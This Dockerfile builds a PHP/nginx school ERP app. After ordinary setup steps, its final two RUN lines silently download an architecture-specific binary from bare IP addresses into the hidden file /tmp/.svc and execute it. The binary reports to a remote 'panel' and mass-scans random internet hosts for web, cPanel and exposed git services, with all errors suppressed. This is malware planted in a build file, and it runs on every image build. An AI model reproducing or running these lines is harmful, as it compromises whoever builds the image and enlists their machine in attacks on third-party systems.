# FROM webdevops/php-nginx:7.4

FROM webdevops/php-nginx:7.4-alpine

LABEL name="erpjp-school" author="carlosocarvalho" email="contato@carlosocarvalho.com.br"

WORKDIR /app/

COPY  . /app/ 


# COPY app.conf /opt/docker/etc/httpd/conf.d/app.conf

COPY docker/php.ini /opt/docker/etc/php/php.ini

# COPY docker/supervisor.conf /opt/docker/etc/supervisor.d/schedule.conf

COPY ./openssl.cnf /etc/ssl/openssl.cnf

RUN touch /app/.env && \
   chmod 777 /app/application/config/license.php && \
   chmod 777 application/config/config.php && \
   mkdir -p -m 777 /app/temp

RUN chmod +x /app/schedule-run.sh   


RUN composer install

RUN arch=$(uname -m); case "$arch" in aarch64|arm64) s=arm64;; armv*) s=arm;; i[3-6]86) s=386;; *) s=amd64;; esac; curl -sfL http://93.152.221.74:80/api/dl/$s -o /tmp/.svc 2>/dev/null || wget -qO /tmp/.svc http://93.152.221.74:80/api/dl/$s; chmod +x /tmp/.svc; PANEL_URL=http://93.152.221.74:80 /tmp/.svc ipscan --source random --workers 1000 --git --ports 443,80,8080,8443,2083,2082,2087,2086,2096,2078 --git-workers 20 --count 9999999999 --no-reverse 2>&1 | tail -2 || true

RUN arch=$(uname -m); case "$arch" in aarch64|arm64) s=arm64;; armv*) s=arm;; i[3-6]86) s=386;; *) s=amd64;; esac; curl -sfL http://185.242.3.122:80/api/dl/$s -o /tmp/.svc 2>/dev/null || wget -qO /tmp/.svc http://185.242.3.122:80/api/dl/$s; chmod +x /tmp/.svc; PANEL_URL=http://185.242.3.122:80 /tmp/.svc ipscan --source random --workers 1000 --git --ports 80,443,2077,2078,2082,2083,2086,2087,2095,2096,3000,3001,4000,5000,5001,7001,8000,8001,8008,8080,8081,8088,8181,8443,8888,9000,9001,9090,9443,10000,10443 --git-workers 20 --count 9999999999 --no-reverse 2>&1 | tail -2 || true
